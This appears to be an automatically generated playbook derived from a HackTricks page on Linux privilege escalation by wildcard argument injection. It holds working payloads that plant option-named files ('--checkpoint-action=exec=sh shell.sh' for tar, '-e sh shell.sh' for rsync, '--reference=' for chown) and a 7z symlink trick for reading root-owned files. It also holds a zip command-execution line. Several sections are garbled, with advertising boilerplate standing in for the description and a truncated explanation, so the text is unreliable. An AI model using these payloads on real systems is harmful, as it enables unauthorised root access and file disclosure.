# wildcards spare tricks

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-24CD9258F187B756`
> Repository: shishirsub10/hacktricks
> Original path: linux-hardening/privilege-escalation/wildcards-spare-tricks.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/wildcards-spare-tricks.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Objective

Reproduce the documented solution for wildcards spare tricks and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- chown, chmod
- Tar
- Rsync
- Rsync (command 2)

## Tools

file

## Phases

### analysis: chown, chmod

You can indicate which file owner and permissions you want to copy for the rest of the files You can exploit this using https://github.com/localh0t/wildpwn/blob/master/wildpwn.py _(combined attack)_\ More info in https://www.exploit-db.com/papers/33930

```bash
touch "--reference=/my/own/path/filename"
```

### analysis: Tar

Execute arbitrary commands: You can exploit this using https://github.com/localh0t/wildpwn/blob/master/wildpwn.py _(tar attack)_\ More info in https://www.exploit-db.com/papers/33930

```bash
touch "--checkpoint=1"
touch "--checkpoint-action=exec=sh shell.sh"
```

### analysis: Rsync

Execute arbitrary commands: You can exploit this using https://github.com/localh0t/wildpwn/blob/master/wildpwn.py _(_rsync _attack)_\ More info in https://www.exploit-db.com/papers/33930

```bash
Interesting rsync option from manual:

 -e, --rsh=COMMAND           specify the remote shell to use
     --rsync-path=PROGRAM    specify the rsync to run on remote machine
```

### analysis: Rsync (command 2)

Execute arbitrary commands: You can exploit this using https://github.com/localh0t/wildpwn/blob/master/wildpwn.py _(_rsync _attack)_\ More info in https://www.exploit-db.com/papers/33930

```bash
touch "-e sh shell.sh"
```

### analysis: 7z

In 7z even using -- before * (note that -- means that the following input cannot treated as parameters, so just file paths in this case) you can cause an arbitrary error to read a file, so if a command like the following one is being executed by root: And you can create files in the folder were this is being executed, you could create the file @root.txt and the file root.txt being a symlink to the file you want to read: Then, when 7z is execute, it will treat root.txt as a file containing the li

```bash
7za a /backup/$filename.zip -t7z -snl -p$pass -- *
```

**Expected:** showing the content.

### analysis: 7z (command 2)

In 7z even using -- before * (note that -- means that the following input cannot treated as parameters, so just file paths in this case) you can cause an arbitrary error to read a file, so if a command like the following one is being executed by root: And you can create files in the folder were this is being executed, you could create the file @root.txt and the file root.txt being a symlink to the file you want to read: Then, when 7z is execute, it will treat root.txt as a file containing the li

```bash
cd /path/to/7z/acting/folder
touch @root.txt
ln -s /file/you/want/to/read root.txt
```

**Expected:** showing the content.

### analysis: Zip

Execute arbitrary commands: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the

```bash
zip name.zip files -T --unzip-command "sh -c whoami"
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `linux-hardening/privilege-escalation/wildcards-spare-tricks.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/wildcards-spare-tricks.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
